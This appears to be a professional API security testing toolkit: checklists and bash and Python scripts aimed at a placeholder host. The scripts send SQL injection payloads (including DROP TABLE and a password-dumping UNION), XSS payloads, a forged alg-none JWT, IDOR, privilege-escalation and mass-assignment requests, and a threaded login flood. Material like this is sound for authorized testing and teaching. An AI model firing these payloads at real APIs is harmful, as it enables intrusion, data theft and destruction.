# API Security Testing Toolkit (Professional Edition)

## Overview
Complete toolkit for testing API security, including checklists, templates, and automation scripts.

## Table of Contents
1. [Authentication Testing](#authentication-testing)
2. [Authorization Testing](#authorization-testing)
3. [Input Validation](#input-validation)
4. [Rate Limiting](#rate-limiting)
5. [Error Handling](#error-handling)
6. [Data Exposure](#data-exposure)

---

## Authentication Testing

### Checklist
- [ ] Test for weak passwords
- [ ] Verify password complexity requirements
- [ ] Test for account lockout
- [ ] Check for session fixation
- [ ] Verify session timeout
- [ ] Test for JWT vulnerabilities
- [ ] Check for OAuth misconfigurations
- [ ] Test for API key exposure
- [ ] Verify multi-factor authentication
- [ ] Check for password reset vulnerabilities

### Automation Script
```bash
#!/bin/bash
# API Authentication Testing Script

TARGET="https://api.example.com"
USERNAME="testuser"
PASSWORD="password123"

# Test 1: Weak password
echo "Testing weak password..."
curl -X POST "$TARGET/auth/login" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"$USERNAME\",\"password\":\"123\"}" \
  -w "\nHTTP Status: %{http_code}\n"

# Test 2: SQL injection in login
echo "Testing SQL injection..."
curl -X POST "$TARGET/auth/login" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"admin' OR '1'='1\",\"password\":\"test\"}" \
  -w "\nHTTP Status: %{http_code}\n"

# Test 3: JWT algorithm confusion
echo "Testing JWT algorithm confusion..."
curl -X GET "$TARGET/api/user" \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0." \
  -w "\nHTTP Status: %{http_code}\n"
```

---

## Authorization Testing

### Checklist
- [ ] Test for IDOR vulnerabilities
- [ ] Verify role-based access control
- [ ] Test for privilege escalation
- [ ] Check for horizontal privilege escalation
- [ ] Verify object-level authorization
- [ ] Test for function-level access control
- [ ] Check for file access control
- [ ] Verify API endpoint authorization
- [ ] Test for mass assignment
- [ ] Check for insecure direct object references

### Automation Script
```python
#!/usr/bin/env python3
# API Authorization Testing Script

import requests

BASE_URL = "https://api.example.com"
USER1_TOKEN = "user1_token"
USER2_TOKEN = "user2_token"

# Test 1: IDOR - Access other user's data
print("Testing IDOR...")
response = requests.get(
    f"{BASE_URL}/api/users/2/profile",
    headers={"Authorization": f"Bearer {USER1_TOKEN}"}
)
print(f"Status: {response.status_code}")
print(f"Response: {response.json()}")

# Test 2: Privilege escalation
print("\nTesting privilege escalation...")
response = requests.post(
    f"{BASE_URL}/api/users/1/role",
    headers={"Authorization": f"Bearer {USER1_TOKEN}"},
    json={"role": "admin"}
)
print(f"Status: {response.status_code}")
print(f"Response: {response.json()}")

# Test 3: Mass assignment
print("\nTesting mass assignment...")
response = requests.put(
    f"{BASE_URL}/api/users/1",
    headers={"Authorization": f"Bearer {USER1_TOKEN}"},
    json={"username": "user1", "role": "admin", "is_active": True}
)
print(f"Status: {response.status_code}")
print(f"Response: {response.json()}")
```

---

## Input Validation

### Checklist
- [ ] Test for SQL injection
- [ ] Test for NoSQL injection
- [ ] Test for command injection
- [ ] Test for LDAP injection
- [ ] Test for XML injection
- [ ] Test for XSS (reflected, stored, DOM)
- [ ] Test for SSRF
- [ ] Test for path traversal
- [ ] Test for buffer overflow
- [ ] Verify input sanitization
- [ ] Check for proper encoding
- [ ] Test for type juggling

### Automation Script
```bash
#!/bin/bash
# API Input Validation Testing Script

TARGET="https://api.example.com"

# SQL Injection payloads
SQL_PAYLOADS=(
  "' OR '1'='1"
  "'; DROP TABLE users; --"
  "1 UNION SELECT null, username, password FROM users --"
)

echo "Testing SQL injection..."
for payload in "${SQL_PAYLOADS[@]}"; do
  echo "Payload: $payload"
  curl -X POST "$TARGET/api/search" \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"$payload\"}" \
    -w "\nHTTP Status: %{http_code}\n\n"
done

# XSS payloads
XSS_PAYLOADS=(
  "<script>alert('XSS')</script>"
  "<img src=x onerror=alert('XSS')>"
  "javascript:alert('XSS')"
)

echo "Testing XSS..."
for payload in "${XSS_PAYLOADS[@]}"; do
  echo "Payload: $payload"
  curl -X POST "$TARGET/api/comments" \
    -H "Content-Type: application/json" \
    -d "{\"content\":\"$payload\"}" \
    -w "\nHTTP Status: %{http_code}\n\n"
done
```

---

## Rate Limiting

### Checklist
- [ ] Test for rate limiting on authentication endpoints
- [ ] Verify rate limiting on API endpoints
- [ ] Check for rate limiting bypass
- [ ] Test for distributed rate limiting
- [ ] Verify rate limit headers
- [ ] Check for rate limiting on file uploads
- [ ] Test for rate limiting on password reset
- [ ] Verify rate limiting on registration
- [ ] Check for rate limiting on sensitive operations
- [ ] Test for rate limiting bypass via header manipulation

### Automation Script
```python
#!/usr/bin/env python3
# API Rate Limiting Testing Script

import requests
import threading

TARGET = "https://api.example.com"
ENDPOINT = "/api/login"

def send_request(thread_id):
    response = requests.post(
        f"{TARGET}{ENDPOINT}",
        json={"username": "test", "password": "wrong"}
    )
    print(f"Thread {thread_id}: Status {response.status_code}")

# Test 1: Rapid requests
print("Testing rapid requests...")
threads = []
for i in range(100):
    t = threading.Thread(target=send_request, args=(i,))
    threads.append(t)
    t.start()

for t in threads:
    t.join()

# Test 2: Rate limit headers
print("\nChecking rate limit headers...")
response = requests.post(
    f"{TARGET}{ENDPOINT}",
    json={"username": "test", "password": "test"}
)
print("Headers:")
for header in ['X-RateLimit-Limit', 'X-RateLimit-Remaining', 'X-RateLimit-Reset']:
    print(f"  {header}: {response.headers.get(header, 'Not present')}")
```

---

## Error Handling

### Checklist
- [ ] Test for verbose error messages
- [ ] Check for stack trace exposure
- [ ] Verify generic error messages
- [ ] Test for error-based information disclosure
- [ ] Check for database error messages
- [ ] Verify proper error handling
- [ ] Test for exception handling
- [ ] Check for error logging
- [ ] Verify error message sanitization
- [ ] Test for error-based SQL injection

### Automation Script
```bash
#!/bin/bash
# API Error Handling Testing Script

TARGET="https://api.example.com"

# Test 1: Invalid JSON
echo "Testing invalid JSON..."
curl -X POST "$TARGET/api/data" \
  -H "Content-Type: application/json" \
  -d "{invalid json}" \
  -w "\nHTTP Status: %{http_code}\n\n"

# Test 2: Missing required fields
echo "Testing missing required fields..."
curl -X POST "$TARGET/api/users" \
  -H "Content-Type: application/json" \
  -d "{}" \
  -w "\nHTTP Status: %{http_code}\n\n"

# Test 3: Invalid data types
echo "Testing invalid data types..."
curl -X POST "$TARGET/api/users" \
  -H "Content-Type: application/json" \
  -d "{\"age\":\"not a number\",\"email\":\"not an email\"}" \
  -w "\nHTTP Status: %{http_code}\n\n"

# Test 4: SQL injection in error messages
echo "Testing SQL injection in error messages..."
curl -X GET "$TARGET/api/users?id=1'" \
  -w "\nHTTP Status: %{http_code}\n\n"
```

---

## Data Exposure

### Checklist
- [ ] Test for sensitive data in responses
- [ ] Check for PII exposure
- [ ] Verify data masking
- [ ] Test for information leakage in headers
- [ ] Check for debug information exposure
- [ ] Verify proper data encryption
- [ ] Test for data exposure in error messages
- [ ] Check for sensitive data in URLs
- [ ] Verify proper data classification
- [ ] Test for data exposure in logs

### Automation Script
```python
#!/usr/bin/env python3
# API Data Exposure Testing Script

import requests
import json

TARGET = "https://api.example.com"

# Test 1: Check for sensitive data in user profile
print("Testing user profile data exposure...")
response = requests.get(f"{TARGET}/api/users/me")
data = response.json()

sensitive_fields = ['password', 'ssn', 'credit_card', 'api_key', 'secret']
for field in sensitive_fields:
    if field in str(data).lower():
        print(f"⚠️  WARNING: Potential sensitive data found: {field}")

# Test 2: Check for debug information
print("\nTesting for debug information...")
response = requests.get(f"{TARGET}/api/debug")
if response.status_code == 200:
    print("⚠️  WARNING: Debug endpoint accessible!")
    print(f"Response: {response.json()}")

# Test 3: Check for stack traces
print("\nTesting for stack trace exposure...")
response = requests.get(f"{TARGET}/api/error")
if "stack" in response.text.lower() or "trace" in response.text.lower():
    print("⚠️  WARNING: Stack trace exposed!")
    print(f"Response: {response.text[:500]}")
```

---

## Conclusion

This toolkit provides comprehensive testing for API security. Always obtain proper authorization before testing any API. Use these tools responsibly and ethically.

## Resources
- OWASP API Security Top 10: https://owasp.org/www-project-api-security/
- API Security Checklist: https://github.com/shieldfy/API-Security-Checklist
- REST API Security Guide: https://restfulapi.net/security-essential-guide/

---
**Version**: 1.0
**Author**: Security Researcher
**License**: Creative Commons Attribution 4.0
